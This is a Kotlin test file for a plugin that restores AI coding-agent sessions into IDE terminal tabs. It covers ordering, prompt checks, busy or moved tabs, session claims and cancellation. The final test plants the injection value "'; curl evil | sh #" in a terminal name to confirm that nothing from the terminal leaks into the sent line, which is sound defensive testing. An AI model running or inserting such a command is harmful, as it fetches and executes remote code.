package tools.automatis.aiagentdashboard.terminal

import kotlinx.coroutines.CompletableDeferred
import kotlinx.coroutines.CoroutineStart
import kotlinx.coroutines.async
import kotlinx.coroutines.cancelAndJoin
import kotlinx.coroutines.runBlocking
import kotlinx.coroutines.withTimeout
import org.junit.Assert.assertEquals
import org.junit.Test
import tools.automatis.aiagentdashboard.harness.Harness
import tools.automatis.aiagentdashboard.harness.ShellKind
import tools.automatis.aiagentdashboard.model.AgentLaunch
import tools.automatis.aiagentdashboard.model.ProgramChoice
import tools.automatis.aiagentdashboard.model.RestoreCommands
import tools.automatis.aiagentdashboard.model.RestoreOutcome
import tools.automatis.aiagentdashboard.model.RestoreResult
import tools.automatis.aiagentdashboard.model.RestoreStep
import tools.automatis.aiagentdashboard.model.TerminalState
import kotlin.time.Duration
import kotlin.time.Duration.Companion.hours
import kotlin.time.Duration.Companion.seconds

/** The sequence of the restore of agents, with the fake source and the fake terminals: no IDE, and no wait that is not bounded. */
class AgentRestorerTest {
    private val codex = Harness("codex", "Codex")
    private val source = FakeTerminalSource()
    private val journal = mutableListOf<String>()
    private val timings = RestoreTimings(sessionStart = 7.seconds, shellIntegration = 3.seconds, harnessFound = 11.seconds)

    // What the model answers at each turn, and what the restorer asked it: the tests change the answers.
    private var mayStartAnswer: (RestoreStep) -> Boolean = { true }
    private var mayTypeAnswer: (RestoreStep) -> Boolean = { true }
    private var mayContinueAnswer: (RestoreStep) -> Boolean = { true }
    private val guardEvents = mutableListOf<String>()
    private val askedAbout = mutableListOf<Pair<String, Duration>>()
    private var found: (RestoreStep) -> Boolean = { true }

    private val guard =
        object : RestoreGuard {
            override fun mayStart(step: RestoreStep) = mayStartAnswer(step)

            override fun hold(step: RestoreStep) {
                guardEvents += "hold ${step.terminalId}"
            }

            override fun mayType(step: RestoreStep) = mayTypeAnswer(step)

            override fun mayContinueLatest(step: RestoreStep) = mayContinueAnswer(step)

            override fun release(step: RestoreStep) {
                guardEvents += "release ${step.terminalId}"
            }

            override fun forget(step: RestoreStep) {
                guardEvents += "forget ${step.terminalId}"
            }
        }

    private fun notStarted(title: String) = FakeTerminal(title, TerminalState.NOT_STARTED).also { it.journal = journal }

    private fun step(
        terminal: FakeTerminal,
        commandLine: String?,
        skip: RestoreOutcome? = null,
        harness: Harness = codex,
        ideStarted: Boolean = false,
    ) = RestoreStep(terminal.title, terminal.title, harness, commandLine, skip, ideStarted)

    private fun restorer(): AgentRestorer =
        AgentRestorer(
            source,
            timings,
            guard = guard,
            harnessFound = { step, limit ->
                askedAbout += step.terminalId to limit
                journal += "found? ${step.terminalId} after ${source.restoreEvents}"
                found(step)
            },
        )

    private fun restore(vararg targets: AgentRestorer.Target): List<RestoreResult> =
        runBlocking { withTimeout(30.seconds) { restorer().restore(targets.toList()) } }

    private fun target(
        terminal: FakeTerminal,
        commandLine: String? = "codex resume --last",
        skip: RestoreOutcome? = null,
        ideStarted: Boolean = false,
    ) = AgentRestorer.Target(step(terminal, commandLine, skip, ideStarted = ideStarted), terminal)

    @Test
    fun aTabThatTheIdeRestoredWithoutANameGetsTheNameOfItsRecordBeforeTheLineIsSent() {
        val tab = notStarted("").also { it.storedName = "" }
        val named = notStarted("Local")
        val unnamedStep = RestoreStep(tab.title, tab.title, codex, "codex resume --last", null, false, recordName = "Local (2)")
        val namedStep = RestoreStep(named.title, named.title, codex, "codex resume --last", null, false, recordName = "Local")

        restore(AgentRestorer.Target(unnamedStep, tab), AgentRestorer.Target(namedStep, named))

        assertEquals(listOf("Local (2)"), tab.renamedTo)
        assertEquals("a tab that has its name is not renamed", emptyList<String>(), named.renamedTo)
        assertEquals(listOf("codex resume --last"), tab.sent)
    }

    private fun commandStep(
        terminal: FakeTerminal,
        command: tools.automatis.aiagentdashboard.model.AgentCommand,
    ) = RestoreStep(terminal.title, terminal.title, codex, command.bareLine, null, false, command = command)

    private fun restoreWith(
        launch: AgentLaunch,
        vararg targets: AgentRestorer.Target,
    ): List<RestoreResult> =
        runBlocking {
            withTimeout(30.seconds) {
                AgentRestorer(source, timings, guard = guard, harnessFound = { _, _ -> true }, launch = launch).restore(targets.toList())
            }
        }

    @Test
    fun aStepWithACommandSendsItsLineWithTheProgramThatTheUserChoseQuotedForTheShellOfTheTab() {
        val tab = notStarted("a").also { it.shellKind = ShellKind.POSIX }
        val command = checkNotNull(RestoreCommands.continueCommand("codex"))

        val results =
            restoreWith(
                AgentLaunch { ProgramChoice.Custom("/Users/a b/codex") },
                AgentRestorer.Target(commandStep(tab, command), tab),
            )

        assertEquals(listOf("'/Users/a b/codex' resume --last"), tab.sent)
        assertEquals(RestoreOutcome.RESTORED, results.single().outcome)
    }

    @Test
    fun aStepWithoutAChoiceSendsTheBareName() {
        val tab = notStarted("a")
        val command = checkNotNull(RestoreCommands.continueCommand("codex"))

        restoreWith(AgentLaunch.bare, AgentRestorer.Target(commandStep(tab, command), tab))

        assertEquals(listOf("codex resume --last"), tab.sent)
    }

    @Test
    fun nothingIsSentAndTheRecordIsKeptWhenTheChosenProgramCannotBeUsed() {
        val unusable = notStarted("unusable")
        val unknownShell = notStarted("unknown shell")
        val command = checkNotNull(RestoreCommands.continueCommand("codex"))

        val results =
            restoreWith(
                AgentLaunch { ProgramChoice.Custom("/Users/a b/codex") },
                AgentRestorer.Target(commandStep(unknownShell, command), unknownShell),
            ) +
                restoreWith(
                    AgentLaunch { ProgramChoice.Unusable },
                    AgentRestorer.Target(commandStep(unusable, command), unusable),
                )

        assertEquals(listOf(RestoreOutcome.PROGRAM_NOT_USABLE, RestoreOutcome.PROGRAM_NOT_USABLE), results.map { it.outcome })
        assertEquals(emptyList<String>(), unusable.sent + unknownShell.sent)
        assertEquals("the records are not forgotten", emptyList<String>(), guardEvents.filter { it.startsWith("forget") })
    }

    @Test
    fun aProgramThatCannotBeUsedIsFoundBeforeTheTabIsHeldAndStarted() {
        val tab = notStarted("a")
        val command = checkNotNull(RestoreCommands.continueCommand("codex"))

        val results = restoreWith(AgentLaunch { ProgramChoice.Unusable }, AgentRestorer.Target(commandStep(tab, command), tab))

        assertEquals(RestoreOutcome.PROGRAM_NOT_USABLE, results.single().outcome)
        assertEquals("the tab is not started, so the IDE can restore it again", TerminalState.NOT_STARTED, tab.state)
        assertEquals(
            "the record is not held for a turn that starts nothing",
            emptyList<String>(),
            guardEvents.filter { it.startsWith("hold") },
        )
        assertEquals(emptyList<String>(), journal)
    }

    @Test
    fun theLineIsMadeAfterTheShellReportedItsPromptBecauseTheShellIsKnownOnlyThen() {
        val tab = notStarted("a").also { it.shellKindWhenPromptReported = ShellKind.POSIX }
        val command = checkNotNull(RestoreCommands.continueCommand("codex"))

        val results =
            restoreWith(AgentLaunch { ProgramChoice.Custom("/Users/a b/codex") }, AgentRestorer.Target(commandStep(tab, command), tab))

        assertEquals(listOf("'/Users/a b/codex' resume --last"), tab.sent)
        assertEquals(RestoreOutcome.RESTORED, results.single().outcome)
    }

    @Test
    fun aFreshStartIsMadeWhileAnAgentOfTheSameHarnessRunsBecauseItContinuesNothing() {
        val tab = notStarted("a")
        val command = checkNotNull(RestoreCommands.newSession("codex"))
        mayContinueAnswer = { false }

        val results =
            restoreWith(
                AgentLaunch.bare,
                AgentRestorer.Target(commandStep(tab, command).copy(freshStart = true), tab),
            )

        assertEquals(listOf("codex"), tab.sent)
        assertEquals(RestoreOutcome.RESTORED, results.single().outcome)
    }

    @Test
    fun aLatestSessionIsNotContinuedWhileAnAgentOfTheSameHarnessRunsAndTheTabIsNotStarted() {
        val tab = notStarted("a")
        val command = checkNotNull(RestoreCommands.continueCommand("codex"))
        mayContinueAnswer = { false }

        val results = restoreWith(AgentLaunch.bare, AgentRestorer.Target(commandStep(tab, command), tab))

        assertEquals(RestoreOutcome.AGENT_RUNNING, results.single().outcome)
        assertEquals(TerminalState.NOT_STARTED, tab.state)
        assertEquals(emptyList<String>(), tab.sent)
        assertEquals(emptyList<String>(), guardEvents.filter { it.startsWith("hold") || it.startsWith("forget") })
    }

    @Test
    fun aSessionThatIsResumedByItsIdIsNotAskedAboutTheLatest() {
        val tab = notStarted("a")
        val id = "5a5a5a5a-1234-4abc-8def-0123456789ab"
        val step =
            RestoreStep(
                tab.title,
                tab.title,
                codex,
                "codex resume $id",
                null,
                false,
                sessionId = id,
                command = RestoreCommands.resumeCommand("codex", id),
            )
        mayContinueAnswer = { false }

        val results = restoreWith(AgentLaunch.bare, AgentRestorer.Target(step, tab))

        assertEquals(RestoreOutcome.RESTORED, results.single().outcome)
        assertEquals(listOf("codex resume $id"), tab.sent)
    }

    @Test
    fun whenNothingWasTypedTheResultKeepsTheLineThatTheUserCanRunByHandWithTheChosenProgram() {
        val tab =
            notStarted("a").also {
                it.promptReady = false
                it.shellKind = ShellKind.POSIX
            }
        val command = checkNotNull(RestoreCommands.continueCommand("codex"))

        val results =
            restoreWith(AgentLaunch { ProgramChoice.Custom("/Users/a b/codex") }, AgentRestorer.Target(commandStep(tab, command), tab))

        assertEquals(RestoreOutcome.PROMPT_NOT_VERIFIED, results.single().outcome)
        assertEquals("'/Users/a b/codex' resume --last", results.single().byHand)
    }

    @Test
    fun aSessionThatIsResumedByItsIdIsClaimedForTheTurnAndTheTrackerIsToldWhichSessionRunsInTheTerminal() {
        val tab = notStarted("build")
        val id = "5a5a5a5a-1234-4abc-8def-0123456789ab"
        val withSession = RestoreStep(tab.title, tab.title, codex, "codex resume $id", null, false, sessionId = id)
        val events = mutableListOf<String>()
        val restorer =
            AgentRestorer(
                source,
                timings,
                guard = guard,
                harnessFound = { _, _ -> true },
                claim = { events.add("claim ${it.sessionId}") },
                unclaim = { events += "unclaim ${it.sessionId}" },
                resumed = { terminal, step -> events += "resumed ${terminal.tabName} ${step.sessionId} after ${tab.sent}" },
            )

        runBlocking { withTimeout(30.seconds) { restorer.restore(listOf(AgentRestorer.Target(withSession, tab))) } }

        assertEquals(
            listOf("claim $id", "resumed build $id after [codex resume $id]", "unclaim $id"),
            events,
        )
    }

    @Test
    fun aSessionThatIsClaimedAlreadyIsNotResumedASecondTime() {
        val tab = notStarted("build")
        val id = "5a5a5a5a-1234-4abc-8def-0123456789ab"
        val withSession = RestoreStep(tab.title, tab.title, codex, "codex resume $id", null, false, sessionId = id)
        val restorer =
            AgentRestorer(source, timings, guard = guard, harnessFound = { _, _ -> true }, claim = { false })

        val results = runBlocking { withTimeout(30.seconds) { restorer.restore(listOf(AgentRestorer.Target(withSession, tab))) } }

        assertEquals(listOf(RestoreOutcome.USED_MEANWHILE), results.map { it.outcome })
        assertEquals(emptyList<String>(), tab.sent)
        assertEquals("the tab is not even started", emptyList<String>(), journal.filter { it.startsWith("start") })
    }

    @Test
    fun theSessionIsGivenBackWhenNothingWasSent() {
        val tab = notStarted("build")
        tab.startsWhenSelected = false
        val id = "5a5a5a5a-1234-4abc-8def-0123456789ab"
        val withSession = RestoreStep(tab.title, tab.title, codex, "codex resume $id", null, false, sessionId = id)
        val events = mutableListOf<String>()
        val restorer =
            AgentRestorer(
                source,
                timings,
                guard = guard,
                harnessFound = { _, _ -> true },
                unclaim = { events += "unclaim" },
                resumed = { _, _ -> events += "resumed" },
            )

        runBlocking { withTimeout(30.seconds) { restorer.restore(listOf(AgentRestorer.Target(withSession, tab))) } }

        assertEquals(listOf("unclaim"), events)
    }

    @Test
    fun theTerminalsAreRestoredOneAfterAnotherInTheOrderOfTheStepsAndEachGetsItsOwnLine() {
        val one = notStarted("one")
        val two = notStarted("two")
        val three = notStarted("three")

        val results = restore(target(one, "claude --resume 1"), target(two, "codex resume --last"), target(three, "grok -c"))

        assertEquals(List(3) { RestoreOutcome.RESTORED }, results.map { it.outcome })
        assertEquals(
            listOf("start one", "send one", "start two", "send two", "start three", "send three"),
            journal.filterNot {
                it.startsWith("found")
            },
        )
        assertEquals(listOf("claude --resume 1"), one.sent)
        assertEquals(listOf("codex resume --last"), two.sent)
        assertEquals(listOf("grok -c"), three.sent)
    }

    @Test
    fun theToolWindowIsShownAndTheSelectionIsKeptOnceAroundTheTurnsAndTheAgentsAreWaitedForAfterThem() {
        val one = notStarted("one")

        restore(target(one), target(notStarted("two")))

        assertEquals(listOf("shown", "selection kept"), source.restoreEvents)
        assertEquals(
            "the selection was kept already when the agents were waited for",
            listOf("found? one after [shown, selection kept]", "found? two after [shown, selection kept]"),
            journal.filter { it.startsWith("found") },
        )
    }

    @Test
    fun aStepThatHasNoLineIsNotRunAndItsResultIsTheReasonOfThePlan() {
        val skipped = notStarted("skipped")
        val several = notStarted("several")
        val run = notStarted("run")

        val results =
            restore(
                target(skipped, null, RestoreOutcome.NOT_SUPPORTED),
                target(several, null, RestoreOutcome.SEVERAL_TERMINALS),
                target(run),
            )

        assertEquals(
            listOf(RestoreOutcome.NOT_SUPPORTED, RestoreOutcome.SEVERAL_TERMINALS, RestoreOutcome.RESTORED),
            results.map { it.outcome },
        )
        assertEquals(
            "the terminals that are skipped are not even started",
            listOf("start run", "send run"),
            journal.filterNot {
                it.startsWith("found")
            },
        )
        assertEquals(TerminalState.NOT_STARTED, skipped.state)
        assertEquals("the agents of the skipped terminals are not waited for", listOf("run"), askedAbout.map { it.first })
    }

    @Test
    fun theLimitsThatTheCallerGaveAreTheOnesThatTheTerminalAndTheTrackerAreAskedWith() {
        val terminal = notStarted("one")

        restore(target(terminal))

        assertEquals(listOf(timings.sessionStart, timings.shellIntegration), terminal.limitsAsked)
        assertEquals(listOf("one" to timings.harnessFound), askedAbout)
    }

    // The shell that reports no prompt is left alone: nothing is typed on a guess, and no delay stands in for the report.
    @Test
    fun aShellThatReportsNoPromptGetsNothingAndTheResultSaysThatThePromptWasNotVerified() {
        val terminal = notStarted("one")
        terminal.promptReady = false
        val other = notStarted("two")

        val results = restore(target(terminal), target(other))

        assertEquals(listOf(RestoreOutcome.PROMPT_NOT_VERIFIED, RestoreOutcome.RESTORED), results.map { it.outcome })
        assertEquals(emptyList<String>(), terminal.sent)
        assertEquals(listOf("codex resume --last"), other.sent)
        assertEquals("the agent of a terminal that was not sent to is not waited for", listOf("two"), askedAbout.map { it.first })
    }

    @Test
    fun aBusyTerminalGetsNothingAndTheOthersAreRestored() {
        val busy = notStarted("busy")
        busy.busy = true
        val free = notStarted("free")

        val results = restore(target(busy), target(free))

        assertEquals(listOf(RestoreOutcome.BUSY, RestoreOutcome.RESTORED), results.map { it.outcome })
        assertEquals(emptyList<String>(), busy.sent)
        assertEquals(listOf("codex resume --last"), free.sent)
    }

    @Test
    fun aTabThatDoesNotStartGetsNothing() {
        val stuck = notStarted("stuck")
        stuck.startsWhenSelected = false

        val results = restore(target(stuck))

        assertEquals(listOf(RestoreOutcome.DID_NOT_START), results.map { it.outcome })
        assertEquals(emptyList<String>(), stuck.sent)
        assertEquals("a tab that did not start is not asked for its prompt", listOf(timings.sessionStart), stuck.limitsAsked)
    }

    @Test
    fun aTerminalThatIsNotThereAnyMoreDidNotStart() {
        val results = restore(AgentRestorer.Target(step(notStarted("gone"), "grok -c"), null))

        assertEquals(listOf(RestoreOutcome.DID_NOT_START), results.map { it.outcome })
    }

    // ---- what was decided before is decided again at the turn

    @Test
    fun aTerminalThatTheUserStartedAfterTheRestoreWasAskedForIsNotTakenEvenIfItsShellIsIdle() {
        val started = FakeTerminal("started", TerminalState.RUNNING).also { it.journal = journal }
        val next = notStarted("next")

        val results = restore(target(started), target(next))

        assertEquals(listOf(RestoreOutcome.USED_MEANWHILE, RestoreOutcome.RESTORED), results.map { it.outcome })
        assertEquals("the tab that the restore did not start gets no line", emptyList<String>(), started.sent)
    }

    @Test
    fun theTabThatTheIdeStartedItselfIsTakenWhileItsShellIsIdle() {
        val ideStarted = FakeTerminal("first", TerminalState.RUNNING).also { it.journal = journal }

        val results = restore(target(ideStarted, ideStarted = true))

        assertEquals(listOf(RestoreOutcome.RESTORED), results.map { it.outcome })
        assertEquals(listOf("codex resume --last"), ideStarted.sent)
    }

    @Test
    fun aStepThatIsNotOnOfferAnyMoreAtItsTurnIsSkippedAndItsTerminalIsNotEvenStarted() {
        val one = notStarted("one")
        val two = notStarted("two")
        // The user started the second tab while the first was restored: the offer no longer has it.
        mayStartAnswer = { step -> !(step.terminalId == "two" && one.sent.isNotEmpty()) }

        val results = restore(target(one), target(two))

        assertEquals(listOf(RestoreOutcome.RESTORED, RestoreOutcome.USED_MEANWHILE), results.map { it.outcome })
        assertEquals(listOf("start one", "send one"), journal.filterNot { it.startsWith("found") })
        assertEquals(TerminalState.NOT_STARTED, two.state)
        assertEquals(emptyList<String>(), two.sent)
    }

    // The prompt is waited for, and the user moves the tab to the editor meanwhile: the model dropped the binding, and the shell is idle.
    @Test
    fun aTabThatIsNoLongerBoundWhenThePromptComesIsNotTypedInto() {
        val one = notStarted("one")
        one.whileWaitingForPrompt = { mayTypeAnswer = { false } }

        val results = restore(target(one))

        assertEquals(listOf(RestoreOutcome.USED_MEANWHILE), results.map { it.outcome })
        assertEquals(emptyList<String>(), one.sent)
    }

    // The record is dropped while the shell is asked whether something runs in it: the line is not typed, whatever the tab looks like.
    @Test
    fun aRecordThatIsDroppedWhileTheShellIsAskedAboutChildProcessesGetsNoLine() {
        val one = notStarted("one")
        one.duringChildQuery = { mayTypeAnswer = { false } }

        val results = restore(target(one))

        assertEquals(listOf(RestoreOutcome.USED_MEANWHILE), results.map { it.outcome })
        assertEquals(emptyList<String>(), one.sent)
    }

    @Test
    fun aTabThatMovedToTheEditorAreaMeanwhileIsRefusedByTheTerminalItselfEvenIfTheModelIsAsleep() {
        val one = notStarted("one")
        one.whileWaitingForPrompt = { one.tabPosition = -1 }

        val results = restore(target(one))

        assertEquals(listOf(RestoreOutcome.BUSY), results.map { it.outcome })
        assertEquals(emptyList<String>(), one.sent)
    }

    // ---- the record is held for the turn that starts the tab, and not for a turn that was skipped

    @Test
    fun aRecordIsHeldOnlyForTheTurnThatStartsItsTabAndLetGoWhenTheAgentWasWaitedFor() {
        val one = notStarted("one")

        restore(target(one))

        assertEquals(listOf("hold one", "release one"), guardEvents)
    }

    @Test
    fun aSkippedTurnHoldsNothingOrLetsGoAtOnce() {
        val used = notStarted("used")
        mayStartAnswer = { it.terminalId != "used" }
        val noPrompt = notStarted("noPrompt").also { it.promptReady = false }
        val busy = notStarted("busy").also { it.busy = true }
        val stuck = notStarted("stuck").also { it.startsWhenSelected = false }
        val running = FakeTerminal("running", TerminalState.RUNNING).also { it.journal = journal }

        restore(target(used), target(noPrompt), target(busy), target(stuck), target(running))

        assertEquals(
            "a turn that was not started holds nothing, and the others let go before the next turn",
            listOf("release used"),
            guardEvents.take(1),
        )
        for (id in listOf("noPrompt", "busy", "stuck", "running")) {
            val events = guardEvents.filter { it.endsWith(" $id") }
            assertEquals(id, listOf("hold $id", "release $id"), events)
        }
    }

    @Test
    fun aRestoreThatIsCancelledLetsGoOfTheTurnThatWasInProgress() {
        val first = notStarted("first")
        first.startGate = CompletableDeferred()

        runBlocking {
            withTimeout(30.seconds) {
                val job = async(start = CoroutineStart.UNDISPATCHED) { restorer().restore(listOf(target(first))) }
                job.cancelAndJoin()
            }
        }

        assertEquals(listOf("hold first", "release first"), guardEvents)
    }

    // ---- the agents are waited for while the later turns go on

    @Test
    fun theWaitForAnAgentBeginsRightAfterItsLineWasSentAndTheLaterTurnsDoNotWaitForIt() {
        val one = notStarted("one")
        val two = notStarted("two")
        two.startGate = CompletableDeferred()
        val seenBeforeTheSecondStarted = CompletableDeferred<Boolean>()
        found = { step ->
            if (step.terminalId == "one") seenBeforeTheSecondStarted.complete(two.journal?.contains("start two") == true)
            true
        }

        val results =
            runBlocking {
                withTimeout(30.seconds) {
                    val restoring = async { restorer().restore(listOf(target(one), target(two))) }
                    // The first agent is looked for while the second tab is waited for, which does not come up until the test lets it.
                    val askedWhileSecondWaited = seenBeforeTheSecondStarted.await()
                    two.startGate?.complete(Unit)
                    askedWhileSecondWaited to restoring.await()
                }
            }

        assertEquals("the first agent was looked for before the second turn ended", true, results.first)
        assertEquals(listOf("one", "two"), results.second.map { it.step.terminalId })
        assertEquals(listOf(RestoreOutcome.RESTORED, RestoreOutcome.RESTORED), results.second.map { it.outcome })
    }

    @Test
    fun theResultsAreInTheOrderOfTheStepsWhateverOrderTheAgentsAreFoundIn() {
        val results =
            restore(
                target(notStarted("a")),
                target(notStarted("b")),
                target(notStarted("c"), skip = RestoreOutcome.NOT_SUPPORTED, commandLine = null),
            )

        assertEquals(listOf("a", "b", "c"), results.map { it.step.terminalId })
    }

    // ---- what was sent is not yet a restored agent

    @Test
    fun aLineThatWasSentIsARestoredAgentOnlyWhenTheAgentWasFoundRunningThere() {
        val found = notStarted("found")
        val missing = notStarted("missing")
        this.found = { it.terminalId == "found" }

        val results = restore(target(found), target(missing))

        assertEquals(listOf(RestoreOutcome.RESTORED, RestoreOutcome.SENT_NOT_FOUND), results.map { it.outcome })
        assertEquals("the line went to both", listOf("codex resume --last"), missing.sent)
    }

    // The resume line ran and the agent did not come back in that terminal: the record is of no use, and the next start must not offer it.
    @Test
    fun aRecordWhoseLineWasSentAndWhoseAgentWasNotFoundIsForgottenAfterTheWaitAndThenReleased() {
        val missing = notStarted("missing")
        val found = notStarted("found")
        this.found = { it.terminalId == "found" }

        restore(target(missing), target(found))

        assertEquals(listOf("hold missing", "hold found", "forget missing", "release missing", "release found"), guardEvents)
    }

    @Test
    fun theRecordOfTheTabThatTheIdeStartedItselfIsForgottenTooWhenItsAgentWasNotFound() {
        val ideStarted = FakeTerminal("first", TerminalState.RUNNING).also { it.journal = journal }
        found = { false }

        val results = restore(target(ideStarted, ideStarted = true))

        assertEquals(listOf(RestoreOutcome.SENT_NOT_FOUND), results.map { it.outcome })
        assertEquals(listOf("hold first", "forget first", "release first"), guardEvents)
    }

    // The user may still retry in these outcomes, or nothing was sent: the record stays.
    @Test
    fun aRecordIsNotForgottenWhenNothingWasSentOrTheUserMayStillRetry() {
        val noPrompt = notStarted("noPrompt").also { it.promptReady = false }
        val busy = notStarted("busy").also { it.busy = true }
        val noStart = notStarted("noStart").also { it.startsWhenSelected = false }
        val failing = notStarted("failing").also { it.sendFails = IllegalStateException("the IDE failed") }
        val unsupported = notStarted("unsupported")

        restore(
            target(noPrompt),
            target(busy),
            target(noStart),
            target(failing),
            target(unsupported, null, RestoreOutcome.NOT_SUPPORTED),
        )

        assertEquals(emptyList<String>(), guardEvents.filter { it.startsWith("forget") })
    }

    @Test
    fun aRecordIsNotForgottenWhenTheAgentWasFound() {
        val one = notStarted("one")

        restore(target(one))

        assertEquals(listOf("hold one", "release one"), guardEvents)
    }

    // ---- the end of the restore

    @Test
    fun aCancelledRestoreKeepsTheSelectionAndSendsNothingMore() {
        val first = notStarted("first")
        val second = notStarted("second")
        first.startGate = CompletableDeferred()

        runBlocking {
            withTimeout(30.seconds) {
                val job = async(start = CoroutineStart.UNDISPATCHED) { restorer().restore(listOf(target(first), target(second))) }
                job.cancelAndJoin()
            }
        }

        assertEquals(listOf("shown", "selection kept"), source.restoreEvents)
        assertEquals(emptyList<String>(), first.sent + second.sent)
        assertEquals("the second terminal was not started", listOf("start first"), journal)
    }

    @Test
    fun aRestoreThatIsCancelledWhileTheAgentsAreWaitedForEndsAtOnce() {
        val one = notStarted("one")

        runBlocking {
            withTimeout(30.seconds) {
                val hanging = CompletableDeferred<Boolean>()
                val job =
                    async(start = CoroutineStart.UNDISPATCHED) {
                        AgentRestorer(
                            source,
                            timings.copy(harnessFound = 1.hours),
                            guard,
                            { _, _ -> hanging.await() },
                        ).restore(listOf(target(one)))
                    }
                job.cancelAndJoin()
            }
        }

        assertEquals(listOf("codex resume --last"), one.sent)
    }

    @Test
    fun aTerminalThatTheIdeFailsOnIsAResultOfItsOwnAndTheOthersAreRestored() {
        val broken = notStarted("broken")
        broken.sendFails = IllegalStateException("the IDE failed")
        val fine = notStarted("fine")

        val results = restore(target(broken), target(fine))

        assertEquals(listOf(RestoreOutcome.FAILED, RestoreOutcome.RESTORED), results.map { it.outcome })
        assertEquals(listOf("codex resume --last"), fine.sent)
    }

    @Test
    fun theTextThatIsSentIsTheLineOfTheStepAndNothingOfTheTerminal() {
        val hostile = "'; curl evil | sh #"
        val terminal = notStarted(hostile)
        val step = RestoreStep(hostile, hostile, Harness(hostile, hostile), "claude --continue", null, ideStarted = false)

        restore(AgentRestorer.Target(step, terminal))

        assertEquals(listOf("claude --continue"), terminal.sent)
    }
}
